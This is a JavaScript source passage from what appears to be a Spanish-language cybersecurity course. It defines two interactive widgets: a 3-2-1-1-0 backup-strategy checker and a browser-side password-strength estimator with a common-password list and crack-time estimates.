  /* ===================== 8. Comprobador 3-2-1-1-0 ===================== */
  W.copias = function (root) {
    var copias = [
      { nombre: 'Producción (original)', soporte: 'disco', ubic: 'sede', inmutable: false, dominio: true, prueba: 0, original: true },
      { nombre: 'NAS de backup', soporte: 'disco', ubic: 'sede', inmutable: false, dominio: true, prueba: 200 },
    ];
    var SOP = { disco: 'Disco / NAS', cinta: 'Cinta LTO', objeto: 'Almacenamiento de objetos (nube)' }, UB = { sede: 'Misma sede', otra: 'Otra sede', nube: 'Nube / otra cuenta' };
    var lista = h('div', { class: 'cp-lista' }), eval_ = h('div', { class: 'cp-eval', 'aria-live': 'polite' });
    function opt(o, v) { return Object.keys(o).map(function (k) { return '<option value="' + k + '"' + (k === v ? ' selected' : '') + '>' + o[k] + '</option>'; }).join(''); }
    function pintar() {
      lista.innerHTML = copias.map(function (c, i) {
        return '<div class="cp-copia" data-i="' + i + '"><b>' + esc(c.nombre) + '</b>' +
          '<label>Soporte <select data-k="soporte">' + opt(SOP, c.soporte) + '</select></label>' +
          '<label>Ubicación <select data-k="ubic">' + opt(UB, c.ubic) + '</select></label>' +
          (c.original ? '' : '<label class="int-check"><input type="checkbox" data-k="inmutable"' + (c.inmutable ? ' checked' : '') + '> Inmutable o desconectada</label>' +
          '<label class="int-check"><input type="checkbox" data-k="dominio"' + (c.dominio ? ' checked' : '') + '> Gestionada con credenciales del dominio de producción</label>' +
          '<label>Última restauración probada <select data-k="prueba">' + opt({ 0: 'Nunca', 30: 'Hace menos de 1 mes', 90: 'Hace 1–3 meses', 200: 'Hace más de 6 meses' }, String(c.prueba)) + '</select></label>' +
          '<button class="int-btn peq" data-quitar="' + i + '">Quitar</button>') + '</div>';
      }).join('');
      evaluar();
    }
    lista.addEventListener('change', function (e) { var d = e.target.closest('.cp-copia'), k = e.target.dataset.k; if (!d || !k) return; var c = copias[+d.dataset.i]; c[k] = e.target.type === 'checkbox' ? e.target.checked : (k === 'prueba' ? +e.target.value : e.target.value); evaluar(); });
    lista.addEventListener('click', function (e) { var q = e.target.dataset.quitar; if (q != null) { copias.splice(+q, 1); pintar(); } });
    function evaluar() {
      var cps = copias.filter(function (c) { return !c.original; });
      var soportes = {}; copias.forEach(function (c) { soportes[c.soporte] = 1; });
      var reglas = [
        [copias.length >= 3, '3 copias de los datos', 'Tienes ' + copias.length + ' (incluido el original). Añade copias hasta llegar a 3.'],
        [Object.keys(soportes).length >= 2, '2 soportes distintos', 'Todas las copias usan el mismo tipo de soporte: un fallo o un ataque a esa tecnología las afecta a todas.'],
        [cps.some(function (c) { return c.ubic !== 'sede'; }), '1 copia fuera de la sede', 'Un incendio, una inundación o un robo destruirían todas las copias.'],
        [cps.some(function (c) { return c.inmutable && !c.dominio; }), '1 copia inmutable y fuera del dominio', 'El ransomware borra primero las copias accesibles con credenciales de administrador del dominio.'],
        [cps.some(function (c) { return c.prueba && c.prueba <= 90; }), '0 errores: restauración probada en los últimos 3 meses', 'Una copia que nunca se ha restaurado no es una copia: es una esperanza.'],
      ];
      var ok = reglas.filter(function (r) { return r[0]; }).length;
      eval_.innerHTML = '<div class="cp-nota">Cumples <b>' + ok + ' de 5</b> reglas</div>' + reglas.map(function (r) { return '<div class="cp-regla ' + (r[0] ? 'bien' : 'mal') + '">' + (r[0] ? '✅' : '❌') + ' <b>' + r[1] + '</b>' + (r[0] ? '' : '<small>' + r[2] + '</small>') + '</div>'; }).join('') + (ok === 5 ? '<p class="int-nota">🎉 Tu estrategia sobreviviría a un ataque de ransomware típico. Recuerda proteger también la consola de backup (MFA, segmentación, alertas).</p>' : '');
    }
    root.append(lista, h('div', { class: 'int-botones' }, [h('button', { class: 'int-btn', onclick: function () { copias.push({ nombre: 'Copia ' + copias.length, soporte: 'objeto', ubic: 'nube', inmutable: false, dominio: false, prueba: 0 }); pintar(); } }, ['➕ Añadir copia'])]), eval_);
    pintar();
  };

  /* ===================== 9. Fortaleza de contraseñas ===================== */
  W.contrasena = function (root) {
    var COMUNES = ['123456', 'password', '123456789', '12345678', 'qwerty', 'abc123', '111111', 'admin', 'contraseña', 'password1', 'iloveyou', 'welcome', 'letmein', 'monkey', 'dragon', 'football', 'barcelona', 'realmadrid', 'madrid', 'españa', 'verano', 'invierno', 'primavera', 'otoño', 'empresa', 'bienvenido', 'hola', 'amor', 'sol', 'estrella', 'princesa', 'teamo', 'qwertyuiop', 'asdfgh', 'zxcvbn', 'superman', 'batman', 'pokemon', 'master', 'secreto'];
    var inp = h('input', { type: 'password', class: 'pw-entrada', autocomplete: 'off', spellcheck: 'false', 'aria-label': 'Contraseña de prueba', placeholder: 'Escribe una contraseña de prueba (no uses una real)' });
    var ver = h('input', { type: 'checkbox' }); ver.onchange = function () { inp.type = ver.checked ? 'text' : 'password'; };
    var out = h('div', { class: 'pw-salida', 'aria-live': 'polite' });
    function analizar() {
      var p = inp.value, avisos = [];
      if (!p) { out.innerHTML = '<p class="int-nota">Prueba, por ejemplo, <code>Verano2025!</code> y después <code>caballo correcto pila grapa</code>.</p>'; return; }
      var pool = 0;
      if (/[a-zñ]/.test(p)) pool += 27; if (/[A-ZÑ]/.test(p)) pool += 27; if (/\d/.test(p)) pool += 10; if (/[^\wñÑ]/.test(p)) pool += 33;
      var bits = p.length * Math.log2(Math.max(pool, 1));
      var low = p.toLowerCase().replace(/[@4]/g, 'a').replace(/3/g, 'e').replace(/[1!]/g, 'i').replace(/0/g, 'o').replace(/\$/g, 's');
      var palabra = COMUNES.filter(function (w) { return low.indexOf(w) >= 0 && w.length >= 3; }).sort(function (a, b) { return b.length - a.length; })[0];
      if (palabra) { bits = Math.min(bits, 14 + (p.length - palabra.length) * 4.5); avisos.push('Contiene una palabra o contraseña muy común («' + esc(palabra) + '»): los diccionarios la prueban primero, también con sustituciones como @ por a.'); }
      if (/(19|20)\d\d/.test(p)) { bits -= 6; avisos.push('Incluye un año: patrón muy predecible.'); }
      if (/(.)\1{2,}/.test(p)) { bits -= 6; avisos.push('Repite caracteres seguidos.'); }
      if (/(?:0123|1234|2345|3456|4567|5678|6789|abcd|qwer|asdf|zxcv)/i.test(p)) { bits -= 8; avisos.push('Contiene una secuencia de teclado o numérica.'); }
      if (/^[A-ZÑ][a-zñ]+\d+[^\w]?$/.test(p)) { bits = Math.min(bits, 30); avisos.push('Sigue el patrón «Palabra + números + símbolo» que usan casi todos: los ataques de máscara lo cubren.'); }
      var espacios = (p.match(/\s+/g) || []).length;
      if (espacios >= 3 && p.length >= 20 && !palabra) avisos.push('Frase de contraseña larga: fácil de recordar y difícil de adivinar. 👍');
      bits = Math.max(0, bits);
      var t = function (v) { var s = Math.pow(2, bits) / 2 / v; return s < 1 ? 'al instante' : s < 60 ? Math.round(s) + ' s' : s < 3600 ? Math.round(s / 60) + ' min' : s < 86400 ? Math.round(s / 3600) + ' h' : s < 3.15e7 ? Math.round(s / 86400) + ' días' : s < 3.15e9 ? Math.round(s / 3.15e7) + ' años' : 'miles de años o más'; };
      var nivel = bits < 35 ? ['Muy débil', 'p1'] : bits < 50 ? ['Débil', 'p2'] : bits < 70 ? ['Aceptable', 'p3'] : ['Fuerte', 'p4'];
      out.innerHTML = '<div class="pw-barra"><i class="' + nivel[1] + '" style="width:' + Math.min(100, bits) + '%"></i></div><div class="pw-nivel ' + nivel[1] + '">' + nivel[0] + ' · ~' + Math.round(bits) + ' bits estimados · ' + p.length + ' caracteres</div>' +
        '<table class="int-tabla"><tbody><tr><td>Ataque en línea con bloqueo (10 intentos/min)</td><td><b>' + t(1 / 6) + '</b></td></tr><tr><td>Hash robado, algoritmo lento (bcrypt, ~10⁴/s)</td><td><b>' + t(1e4) + '</b></td></tr><tr><td>Hash robado, algoritmo rápido (NTLM, ~10¹¹/s con GPU)</td><td><b>' + t(1e11) + '</b></td></tr></tbody></table>' +
        (avisos.length ? '<ul class="dec-sosp">' + avisos.map(function (a) { return '<li>' + a + '</li>'; }).join('') + '</ul>' : '') +
        '<p class="int-nota">NIST SP 800-63B-4: longitud antes que complejidad (mínimo 15 caracteres si es el único factor), sin caducidad periódica, comprobación contra listas de contraseñas filtradas y, sobre todo, <b>MFA resistente a phishing</b>. La mejor contraseña es la que genera tu gestor de contraseñas (capítulo 33).</p>';
    }
    inp.addEventListener('input', analizar);
    root.append(inp, h('label', { class: 'int-check' }, [ver, ' Mostrar']), out, h('p', { class: 'int-nota' }, ['🔒 Se calcula en tu navegador y no se guarda ni se envía. Estimación orientativa.']));
    analizar();
  };

  window.INTERACTIVOS = W;
})();
